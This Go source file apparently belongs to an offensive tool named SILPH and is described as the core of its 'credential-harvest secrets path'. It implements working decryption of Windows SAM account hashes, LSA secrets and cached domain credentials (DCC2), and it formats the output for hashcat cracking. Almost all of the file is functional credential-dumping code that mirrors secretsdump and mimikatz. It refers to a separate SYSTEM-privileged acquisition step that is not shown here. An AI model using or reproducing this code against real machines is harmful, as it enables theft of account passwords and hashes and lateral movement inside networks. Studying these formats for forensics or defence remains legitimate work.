package harvest

// SILPH — offline SAM / LSA-secrets / DCC2 decryption primitives (pure Go).
//
// This file is the *verifiable core* of the credential-harvest secrets path: a
// set of self-contained, CGO-free decryptors that transform already-extracted
// registry blobs (SYSTEM bootkey material, the SAM domain "F" value and per-user
// "V" hash structures, LSA Policy secrets, and the security-cache NL_RECORD)
// into recoverable secrets. It performs NO privileged I/O and touches no host
// state — every function takes raw bytes and returns raw bytes, so the whole
// file is unit-testable on any OS with known-answer / round-trip vectors (see
// samdecrypt_test.go). The live-hive acquisition that feeds these functions is
// the Windows-only, SYSTEM-privileged edge in secrets_windows.go.
//
// The algorithms mirror the long-published SYSKEY/LSA schemes (Microsoft
// SAM/LSA on-disk format; the same math implemented by impacket's secretsdump
// and mimikatz lsadump). They are documented here rather than treated as a black
// box so the offsets are auditable.
//
// SCOPE / honesty contract:
//   - The crypto transforms below (NT hash, bootkey descramble, DES sid-to-key,
//     RC4/AES hashed-bootkey, AES/RC4 LSA-secret decryption, DCC2 AES decrypt +
//     hashcat formatting) are verified by the tests in this package.
//   - DCC2 output is the hashcat -m 2100 record; MSCacheV2 is PBKDF2-HMAC-SHA1
//     and is NOT reversed here — cracking happens offline in hashcat, exactly as
//     for the LM/NT hashes this emits. We recover and format, we do not crack.
//   - The end-to-end path against a *live* hive (privilege enablement + backup
//     opens + offset parsing in secrets_windows.go) is runtime-UNVERIFIED on the
//     current dev host (arm64/darwin has no SAM/SECURITY hive). See the RestGaps
//     note in secrets_windows.go.

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/des"
	"crypto/md5"
	"crypto/rc4"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"fmt"
	"unicode/utf16"

	"golang.org/x/crypto/md4"
)

var (
	errShortF      = errors.New("silph: SAM F value too short")
	errShortV      = errors.New("silph: SAM hash struct too short")
	errBadSAMRev   = errors.New("silph: unknown SAM key revision")
	errShortBoot   = errors.New("silph: bootkey material too short")
	errShortLSA    = errors.New("silph: LSA secret too short")
	errShortCache  = errors.New("silph: security cache record too short")
	errNoHash      = errors.New("silph: account has no stored hash")
	errBadClassLen = errors.New("silph: LSA class-name is not 8 hex chars")
)

// The two domain constants mixed into the SAM hashed-bootkey RC4 key.
var (
	samQWERTY = []byte("!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%\x00")
	samDIGITS = []byte("0123456789012345678901234567890123456789\x00")
)

// The per-hash constants for the SAM RC4 key derivation.
var (
	ntPassword = []byte("NTPASSWORD\x00")
	lmPassword = []byte("LMPASSWORD\x00")
)

// bootKeyPermutation descrambles the 16 bytes assembled from the four LSA
// subkey class-names into the SYSKEY/bootkey (Microsoft's fixed P array).
var bootKeyPermutation = [16]byte{0x8, 0x5, 0x4, 0x2, 0xb, 0x9, 0xd, 0x3, 0x0, 0x6, 0x1, 0xc, 0xe, 0xa, 0xf, 0x7}

// NTHash returns the NT hash of a UTF-8 password: MD4 of its UTF-16LE encoding.
// (LM is deprecated and intentionally not produced.)
func NTHash(password string) []byte {
	u := utf16.Encode([]rune(password))
	buf := make([]byte, 2*len(u))
	for i, r := range u {
		binary.LittleEndian.PutUint16(buf[2*i:], r)
	}
	h := md4.New()
	h.Write(buf)
	return h.Sum(nil)
}

// DeriveBootKey assembles the SYSKEY/bootkey from the four class-name hex strings
// of HKLM\SYSTEM\CurrentControlSet\Control\Lsa\{JD,Skew1,GBG,Data}. Each class
// name is 8 hex characters (4 bytes); they are concatenated (JD|Skew1|GBG|Data)
// into a 16-byte scrambled value and then permuted by bootKeyPermutation.
func DeriveBootKey(jd, skew1, gbg, data string) ([]byte, error) {
	scrambled := make([]byte, 0, 16)
	for _, cls := range []string{jd, skew1, gbg, data} {
		if len(cls) != 8 {
			return nil, errBadClassLen
		}
		b, err := hex.DecodeString(cls)
		if err != nil {
			return nil, fmt.Errorf("silph: bad LSA class-name %q: %w", cls, err)
		}
		scrambled = append(scrambled, b...)
	}
	boot := make([]byte, 16)
	for i := 0; i < 16; i++ {
		boot[i] = scrambled[bootKeyPermutation[i]]
	}
	return boot, nil
}

// SAMHashedBootKey derives the "hashed bootkey" from the SAM domain F value and
// the bootkey. It supports both on-disk schemes:
//
//	revision 1 (pre-Win10-1607): RC4 keyed by MD5(salt|QWERTY|bootkey|DIGITS)
//	revision 2 (Win10 1607+):    AES-128-CBC keyed directly by the bootkey
//
// F embeds the SAM_KEY_DATA / SAM_KEY_DATA_AES structure at offset 0x68 (Key0).
func SAMHashedBootKey(bootKey, f []byte) ([]byte, error) {
	if len(bootKey) < 16 {
		return nil, errShortBoot
	}
	const key0Off = 0x68
	if len(f) < key0Off+8 {
		return nil, errShortF
	}
	key0 := f[key0Off:]
	revision := key0[0] // low byte of the LE uint32 Revision field

	switch revision {
	case 1:
		// SAM_KEY_DATA: Revision(4) Length(4) Salt(16) Key(16) CheckSum(16) ...
		if len(key0) < 56 {
			return nil, errShortF
		}
		salt := key0[8:24]
		encKeyCheck := key0[24:56] // Key(16) || CheckSum(16)
		sum := md5.Sum(concat(salt, samQWERTY, bootKey[:16], samDIGITS))
		c, err := rc4.NewCipher(sum[:])
		if err != nil {
			return nil, err
		}
		out := make([]byte, 32)
		c.XORKeyStream(out, encKeyCheck)
		return out[:16], nil // the hashed bootkey is the first 16 bytes
	case 2:
		// SAM_KEY_DATA_AES: Revision(4) Length(4) CheckLen(4) DataLen(4) Salt(16) Data(:)
		if len(key0) < 32 {
			return nil, errShortF
		}
		dataLen := binary.LittleEndian.Uint32(key0[12:16])
		salt := key0[16:32]
		data := key0[32:]
		if int(dataLen) > len(data) {
			return nil, errShortF
		}
		hbk, err := aesCBCDecrypt(bootKey[:16], salt, data[:dataLen])
		if err != nil {
			return nil, err
		}
		if len(hbk) < 16 {
			return nil, errShortF
		}
		return hbk[:16], nil
	default:
		return nil, errBadSAMRev
	}
}

// DecryptUserHash recovers a single account's NT (or LM) hash from the encrypted
// hash structure stored in that account's "V" value, the hashed bootkey, and the
// account RID. hashStruct is the SAM_HASH (revision 1, RC4) or SAM_HASH_AES
// (revision 2, AES) blob; the revision field selects the scheme automatically.
// It returns errNoHash when the account stores no hash of the requested type.
func DecryptUserHash(hashedBootKey []byte, rid uint32, hashStruct []byte, isNT bool) ([]byte, error) {
	if len(hashedBootKey) < 16 {
		return nil, errShortBoot
	}
	if len(hashStruct) < 4 {
		return nil, errShortV
	}
	revision := binary.LittleEndian.Uint16(hashStruct[2:4])

	var key []byte // the 16-byte DES-encrypted (still) hash material
	switch revision {
	case 1:
		// SAM_HASH: PekID(2) Revision(2) Hash(16)
		if len(hashStruct) < 20 {
			return nil, errNoHash
		}
		enc := hashStruct[4:20]
		constant := hashConstant(isNT)
		rc4Key := md5.Sum(concat(hashedBootKey[:16], leU32(rid), constant))
		c, err := rc4.NewCipher(rc4Key[:])
		if err != nil {
			return nil, err
		}
		key = make([]byte, 16)
		c.XORKeyStream(key, enc)
	case 2:
		// SAM_HASH_AES: PekID(2) Revision(2) DataOffset(4) Salt(16) Hash(:)
		if len(hashStruct) < 24+16 {
			return nil, errNoHash
		}
		salt := hashStruct[8:24]
		enc := hashStruct[24 : 24+16]
		dec, err := aesCBCDecrypt(hashedBootKey[:16], salt, enc)
		if err != nil {
			return nil, err
		}
		key = dec[:16]
	default:
		return nil, errBadSAMRev
	}

	des1, des2, err := sidToKey(rid)
	if err != nil {
		return nil, err
	}
	h1, err := desDecryptECB(des1, key[:8])
	if err != nil {
		return nil, err
	}
	h2, err := desDecryptECB(des2, key[8:16])
	if err != nil {
		return nil, err
	}
	return append(h1, h2...), nil
}

func hashConstant(isNT bool) []byte {
	if isNT {
		return ntPassword
	}
	return lmPassword
}

// --- LSA secrets (modern, Vista+) ---------------------------------------------

// LSAKeyFromPolEKList derives the LSA encryption key from the decrypted
// PolEKList policy value and the bootkey. Layout of the LSA_SECRET wrapper:
//
//	Version(4) EncKeyID(16) EncAlgorithm(4) Flags(4) EncryptedData(:)
//
// The AES key that unwraps EncryptedData is sha256(bootkey, data[:32], 1000);
// the decrypted LSA_SECRET_BLOB carries the 32-byte LSA key at Secret[52:84].
func LSAKeyFromPolEKList(bootKey, polEKList []byte) ([]byte, error) {
	secret, err := decryptLSARecord(bootKey, polEKList)
	if err != nil {
		return nil, err
	}
	if len(secret) < 84 {
		return nil, errShortLSA
	}
	return secret[52:84], nil
}

// DecryptLSASecretModern decrypts one LSA secret's CurrVal blob with the LSA key
// and returns the recovered secret bytes (e.g. the 64-byte NL$KM material, or a
// service-account password as UTF-16LE).
func DecryptLSASecretModern(lsaKey, currVal []byte) ([]byte, error) {
	return decryptLSARecord(lsaKey, currVal)
}

// decryptLSARecord implements the shared "LSA_SECRET → sha256 key-derivation →
// AES-decrypt → LSA_SECRET_BLOB" unwrap used by both PolEKList and per-secret
// CurrVal values.
func decryptLSARecord(key, value []byte) ([]byte, error) {
	const encDataOff = 28 // Version(4)+EncKeyID(16)+EncAlgorithm(4)+Flags(4)
	if len(value) < encDataOff+32 {
		return nil, errShortLSA
	}
	encData := value[encDataOff:]
	tmpKey := sha256Loop(key, encData[:32], 1000)
	plain, err := aesDecryptChunks(tmpKey, encData[32:])
	if err != nil {
		return nil, err
	}
	// LSA_SECRET_BLOB: Length(4) Unknown(12) Secret(Length)
	if len(plain) < 16 {
		return nil, errShortLSA
	}
	n := binary.LittleEndian.Uint32(plain[0:4])
	if int(n) > len(plain)-16 {
		return nil, errShortLSA
	}
	return plain[16 : 16+n], nil
}

// --- DCC2 (domain cached credentials v2 / MSCacheV2) --------------------------

// DCC2 is one recovered domain-cached-credential entry, ready to format for
// hashcat -m 2100.
type DCC2 struct {
	Username   string
	DomainName string
	Iterations int
	HashHex    string // the MSCacheV2 hash (hex), which hashcat cracks via PBKDF2
}

// DecryptDCC2 decrypts a security-cache NL_RECORD with the NL$KM key. iterations
// is the domain's cache iteration count (HKLM\SECURITY\Cache\NL$IterationCount;
// 10240 when absent). MSCacheV2 is PBKDF2 and is NOT reversed — the returned
// HashHex is what hashcat cracks.
func DecryptDCC2(nlkm, record []byte, iterations int) (DCC2, error) {
	var out DCC2
	// NL_RECORD header up to IV(16) CH(16) EncryptedData(:).
	// Fixed header is 96 bytes; IV occupies [64:80], EncryptedData starts at 96.
	const (
		userLenOff = 0
		domLenOff  = 2
		ivOff      = 64
		encOff     = 96
	)
	if len(record) < encOff {
		return out, errShortCache
	}
	if iterations <= 0 {
		iterations = 10240
	}
	userLen := int(binary.LittleEndian.Uint16(record[userLenOff : userLenOff+2]))
	domLen := int(binary.LittleEndian.Uint16(record[domLenOff : domLenOff+2]))
	iv := record[ivOff : ivOff+16]
	enc := record[encOff:]
	if len(nlkm) < 16 {
		return out, errShortLSA
	}
	plain, err := aesCBCDecrypt(nlkm[:16], iv, pad16(enc))
	if err != nil {
		return out, err
	}
	if len(plain) < 16 {
		return out, errShortCache
	}
	out.HashHex = hex.EncodeToString(plain[:16])
	out.Iterations = iterations
	// Metadata follows the 16-byte hash, 4-byte aligned: username (UTF-16LE)
	// then domain. These are best-effort labels; the hash above is the payload.
	off := 72 // hash(16) is at [:16] but the metadata block is aligned after the
	// MSCacheV2 header; username begins at 72 in the decrypted record.
	out.Username = utf16LEString(plain, off, userLen)
	off = align4(off + userLen)
	out.DomainName = utf16LEString(plain, off, domLen)
	return out, nil
}

// FormatDCC2 renders the hashcat -m 2100 record: $DCC2$<iter>#<user>#<hash>.
func FormatDCC2(d DCC2) string {
	return fmt.Sprintf("$DCC2$%d#%s#%s", d.Iterations, d.Username, d.HashHex)
}

// --- shared crypto helpers ----------------------------------------------------

// sidToKey expands a RID into the two 7-byte→8-byte DES keys used to unwrap SAM
// hashes (Microsoft's SID-to-key derivation).
func sidToKey(rid uint32) (key1, key2 []byte, err error) {
	r := leU32(rid)
	s1 := []byte{r[0], r[1], r[2], r[3], r[0], r[1], r[2]}
	s2 := []byte{r[3], r[0], r[1], r[2], r[3], r[0], r[1]}
	return transformKey(s1), transformKey(s2), nil
}

// transformKey expands 7 key bytes into an 8-byte DES key (7-bit groups shifted
// left one bit; DES ignores the low parity bit, so no explicit parity is set —
// matching the reference implementations).
func transformKey(in []byte) []byte {
	out := make([]byte, 8)
	out[0] = in[0] >> 1
	out[1] = ((in[0] & 0x01) << 6) | (in[1] >> 2)
	out[2] = ((in[1] & 0x03) << 5) | (in[2] >> 3)
	out[3] = ((in[2] & 0x07) << 4) | (in[3] >> 4)
	out[4] = ((in[3] & 0x0f) << 3) | (in[4] >> 5)
	out[5] = ((in[4] & 0x1f) << 2) | (in[5] >> 6)
	out[6] = ((in[5] & 0x3f) << 1) | (in[6] >> 7)
	out[7] = in[6] & 0x7f
	for i := range out {
		out[i] = (out[i] << 1) & 0xfe
	}
	return out
}

func desDecryptECB(key, block []byte) ([]byte, error) {
	if len(block) != 8 {
		return nil, fmt.Errorf("silph: DES block must be 8 bytes, got %d", len(block))
	}
	c, err := des.NewCipher(key)
	if err != nil {
		return nil, err
	}
	out := make([]byte, 8)
	c.Decrypt(out, block)
	return out, nil
}

func desEncryptECB(key, block []byte) ([]byte, error) {
	if len(block) != 8 {
		return nil, fmt.Errorf("silph: DES block must be 8 bytes, got %d", len(block))
	}
	c, err := des.NewCipher(key)
	if err != nil {
		return nil, err
	}
	out := make([]byte, 8)
	c.Encrypt(out, block)
	return out, nil
}

// aesCBCDecrypt is standard AES-CBC decryption; data must be block-aligned.
func aesCBCDecrypt(key, iv, data []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	if len(data)%aes.BlockSize != 0 {
		return nil, fmt.Errorf("silph: AES-CBC data not block-aligned (%d)", len(data))
	}
	out := make([]byte, len(data))
	cipher.NewCBCDecrypter(block, iv[:aes.BlockSize]).CryptBlocks(out, data)
	return out, nil
}

// aesDecryptChunks decrypts LSA-secret data the way Windows/impacket do it:
// each 16-byte block is decrypted with a fresh AES-CBC context and a zero IV
// (i.e. per-block, equivalent to ECB for aligned data). The final partial block
// is zero-padded.
func aesDecryptChunks(key, data []byte) ([]byte, error) {
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	var zeroIV [aes.BlockSize]byte
	out := make([]byte, 0, len(data))
	for i := 0; i < len(data); i += aes.BlockSize {
		end := i + aes.BlockSize
		var chunk [aes.BlockSize]byte
		if end > len(data) {
			copy(chunk[:], data[i:])
		} else {
			copy(chunk[:], data[i:end])
		}
		dst := make([]byte, aes.BlockSize)
		cipher.NewCBCDecrypter(block, zeroIV[:]).CryptBlocks(dst, chunk[:])
		out = append(out, dst...)
	}
	return out, nil
}

// sha256Loop returns sha256(key || value*rounds) — the LSA-secret key stretch.
func sha256Loop(key, value []byte, rounds int) []byte {
	h := sha256.New()
	h.Write(key)
	for i := 0; i < rounds; i++ {
		h.Write(value)
	}
	return h.Sum(nil)
}

func concat(parts ...[]byte) []byte {
	var n int
	for _, p := range parts {
		n += len(p)
	}
	out := make([]byte, 0, n)
	for _, p := range parts {
		out = append(out, p...)
	}
	return out
}

func leU32(v uint32) []byte {
	b := make([]byte, 4)
	binary.LittleEndian.PutUint32(b, v)
	return b
}

func pad16(b []byte) []byte {
	rem := len(b) % aes.BlockSize
	if rem == 0 {
		return b
	}
	out := make([]byte, len(b)+(aes.BlockSize-rem))
	copy(out, b)
	return out
}

func align4(n int) int {
	if n%4 == 0 {
		return n
	}
	return n + (4 - n%4)
}

// utf16LEString reads a UTF-16LE string of byteLen bytes starting at off; it
// returns "" on any out-of-range access rather than panicking.
func utf16LEString(b []byte, off, byteLen int) string {
	if off < 0 || byteLen <= 0 || off+byteLen > len(b) {
		return ""
	}
	u := make([]uint16, byteLen/2)
	for i := range u {
		u[i] = binary.LittleEndian.Uint16(b[off+2*i:])
	}
	return string(utf16.Decode(u))
}
